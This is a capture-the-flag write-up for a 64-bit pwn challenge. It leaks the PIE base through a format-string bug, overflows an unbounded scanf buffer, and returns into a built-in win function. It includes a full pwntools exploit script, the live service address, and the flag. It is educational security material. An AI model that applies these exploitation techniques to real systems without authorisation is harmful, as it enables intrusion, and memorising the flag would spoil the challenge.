# DYnasty

**Category:** pwn  **Points:** 400 (0 solves)  **Event:** Shaastra

**Author:** K Teja

## Challenge

> An old-guard gatekeeper stands between you and the DYnasty vault. It echoes back who you claim to be, asks for one more word, and refuses to hand over anything else—and this time, there's no source code to hold your hand.

Service: `nc 34.14.161.157 5000`

Files given: the binary `DYnasty` (no source code).

## TL;DR

The binary leaks a stack value through an unbounded format string, which reveals a saved return address and defeats PIE. A second unbounded `scanf("%s")` then overflows a 64-byte buffer, letting us return to a built-in win function `pf()` that runs `system("cat D_A_flag.txt")`. A single `ret` gadget is inserted before the win address to restore 16-byte stack alignment.

## Solution

### 1. Recon

`file` and `checksec` show an x86-64 PIE binary with NX and Full RELRO, but no stack canary. The lack of a canary means that if we can find a return-address overwrite, nothing stops us; the PIE means we first need an address leak.

![step](img/01-recon.png)

```text
DYnasty: ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped

[*] '/home/kali/Desktop/pwn 2/DYnasty'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

### 2. Disassembly

Disassembling the three relevant functions reveals the whole challenge. `pf()` (`_Z2pfv`, offset `0x1169`) is a win function that calls `system()` on a string — `cat D_A_flag.txt`. `vuln()` (`_Z4vulnv`, offset `0x117f`) allocates a 64-byte buffer at `rbp-0x40`, prints `Enter input: `, runs `scanf("%s")` into it, then `printf(buf)` directly (a format-string bug), then prints `Enter input again: ` and runs a **second** unbounded `scanf("%s")` into the same buffer. `main` (`0x1203`) only calls `vuln`.

![step](img/02-disasm.png)

```text
0000000000001169 <_Z2pfv>:            ; win function
    1177:  call   1040 <system@plt>    ; system("cat D_A_flag.txt")
    117e:  ret

000000000000117f <_Z4vulnv>:
    1183:  sub    rsp,0x40             ; 64-byte buffer at rbp-0x40
    1196:  call   1050 <printf@plt>    ; "Enter input: "
    11b1:  call   1060 <scanf@plt>     ; scanf("%s", buf)   <- unbounded
    11c2:  call   1050 <printf@plt>    ; printf(buf)        <- format string
    11e0:  call   1050 <printf@plt>    ; "Enter input again: "
    11fb:  call   1060 <scanf@plt>     ; scanf("%s", buf)   <- unbounded overflow
    1202:  ret
```

### 3. Leak the PIE base

The first input is sent to `printf` as the format string. Walking the stack with `%N$p`, position 15 holds the saved return address of `vuln` — which points at `main+0x9` (`base+0x120c`). Subtracting the known offset recovers the PIE base.

![step](img/03-leak.png)

```text
Enter input: %15$p
0x55dca76ea20c     <- saved return address = main+0x9
PIE base = leak - 0x120c
```

### 4. Compute the overflow offset

The buffer sits at `rbp-0x40` (64 bytes). Above it are the 8-byte saved `rbp` and then the saved return address at `rbp+8`. The distance from the start of the buffer to the saved RIP is therefore `0x40 + 8 = 72` bytes. Because the second `scanf("%s")` is unbounded, we overflow straight through and overwrite the return address.

![step](img/04-offset.png)

```text
vuln(): buf at rbp-0x40 (64 bytes), saved rbp (8), saved RIP at rbp+8
overflow offset to return address = 0x40 + 8 = 72 bytes
payload = b'A'*72 + p64(base+0x1202) + p64(base+0x1169)
          (ret gadget for 16-byte stack alignment, then pf -> system)
```

### 5. Build and fire the exploit

The payload is 72 bytes of padding, then a bare `ret` gadget (`base+0x1202`), then the address of `pf()` (`base+0x1169`). The extra `ret` re-aligns the stack to a 16-byte boundary so that the `movaps` instructions inside glibc's `system()` do not fault. Returning into `pf()` executes `system("cat D_A_flag.txt")`.

![step](img/06-exploit.png)

```python
pf  = base + 0x1169
ret = base + 0x1202
p.recvuntil(b'Enter input again: ')
p.sendline(b'A'*72 + p64(ret) + p64(pf))
```

### 6. Flag

Running the script against the live service prints the flag. Note that the remote presents a pty, which line-flushes stdout, so the format-string leak is readable live; locally over a plain pipe stdout is fully buffered, so local testing used a PTY.

![step](img/05-flag.png)

```text
FLAG: Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}
```

## Exploit / solve script

```python
#!/usr/bin/env python3
from pwn import *
import sys
context.arch='amd64'; context.log_level='info'

if '--remote' in sys.argv:
    p = remote('34.14.161.157', 5000)
else:
    p = process("/tmp/claude-1000/s/099235170510/scratchpad/DYnasty",
                stdin=PTY, stdout=PTY)

MAIN_OFF=0x120c; PF_OFF=0x1169; RET_OFF=0x1202

p.recvuntil(b'Enter input: ')
p.sendline(b'%15$p')
leak=int(p.recvline().strip(),16)
base=leak-MAIN_OFF
log.success('leak=%#x  base=%#x', leak, base)
assert base & 0xfff==0

pf=base+PF_OFF; ret=base+RET_OFF
p.recvuntil(b'Enter input again: ')
p.sendline(b'A'*72 + p64(ret) + p64(pf))

data=p.recvall(timeout=3)
print(data.decode(errors='replace'))
```

## Flag

```text
Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}
```

## Takeaways

- **Format-string leak to defeat PIE.** An uncontrolled `printf(buf)` lets you read stack values with `%N$p`. A saved return address on the stack is a reliable way to recover the module's load base, since its offset within the binary is fixed.
- **Unbounded `scanf("%s")` is a classic stack overflow.** With no length specifier and no stack canary, writing past a fixed-size buffer overwrites the saved return address directly. The offset is `buffer size + 8` (saved `rbp`).
- **Return-to-win.** When a function already calls `system()` on an attacker-useful string, the exploit is simply redirecting control flow to it — no ROP chain for the command is needed.
- **Stack alignment matters.** glibc's `system()` uses `movaps`, which faults on an unaligned stack. Prepending a single `ret` gadget shifts `rsp` by 8 bytes to restore 16-byte alignment before the win function runs.
- **I/O buffering across transports.** The same binary behaves differently over a pty (line-buffered, leak readable live) versus a plain pipe (fully buffered). Testing locally through a PTY matches the remote's behaviour.
```
